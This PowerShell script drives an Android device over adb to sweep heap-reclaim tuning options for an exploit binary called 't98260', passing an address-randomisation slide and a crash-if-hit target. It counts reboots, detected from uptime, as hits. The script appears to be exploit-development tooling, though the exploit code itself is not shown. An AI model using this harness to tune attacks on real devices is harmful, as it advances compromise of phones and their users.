# Sweep 98260 reclaim knobs against a crash-if-hit target.  A hit reboots the
# device (that is the oracle); a miss is free, so this can run many configs.
param([string]$Slide = "16b7880000", [string]$Rounds = "6")

function Wait-Device {
    for ($i = 0; $i -lt 90; $i++) {
        $d = (adb devices 2>$null) -join ' '
        if ($d -match '\tdevice') {
            $b = (adb shell getprop sys.boot_completed 2>$null) -join ''
            if ($b -match '1') { return $true }
        }
        Start-Sleep -Seconds 4
    }
    return $false
}

function Get-Uptime {
    $u = (adb shell 'cat /proc/uptime' 2>$null) -join ''
    if ($u -match '^\s*([0-9.]+)') { return [double]$Matches[1] }
    return -1
}

$configs = @(
    @{ tag = 'c1'; args = '--pre-pressure 5000';  desc = 'pre-pressure 5k' },
    @{ tag = 'c2'; args = '--pre-pressure 20000'; desc = 'pre-pressure 20k' },
    @{ tag = 'c3'; args = '--stage-ms 2';         desc = 'stage-ms 2' },
    @{ tag = 'c4'; args = '--msf-stages 32 --stage-ms 4'; desc = 'stages 32 / 4ms' },
    @{ tag = 'c5'; args = '--refill 0';           desc = 'refill 0' },
    @{ tag = 'c6'; args = '--drain 8 --pre-pressure 8000'; desc = 'drain 8 + pressure 8k' }
)

foreach ($c in $configs) {
    if (-not (Wait-Device)) { Write-Output "$($c.tag) DEVICE_LOST"; continue }
    $u0 = Get-Uptime
    $cmd = "/data/local/tmp/t98260 --slide $Slide --rounds $Rounds --target addr:0x1 $($c.args)"
    $out = (adb shell $cmd 2>&1) -join "`n"
    $null = Wait-Device
    $u1 = Get-Uptime
    $hit = ($u1 -ge 0 -and $u0 -ge 0 -and $u1 -lt $u0)
    $oracle = if ($out -match 'oracle unchanged') { 'miss' } else { '?' }
    $window = ''
    if ($out -match 'window: posix (\d+) -> (\d+)') { $window = "posix $($Matches[1])->$($Matches[2])" }
    if ($hit) {
        Write-Output "$($c.tag) HIT(reboot) $($c.desc) | $window"
    } else {
        Write-Output "$($c.tag) miss $($c.desc) | $window | uptime $u0->$u1"
    }
}
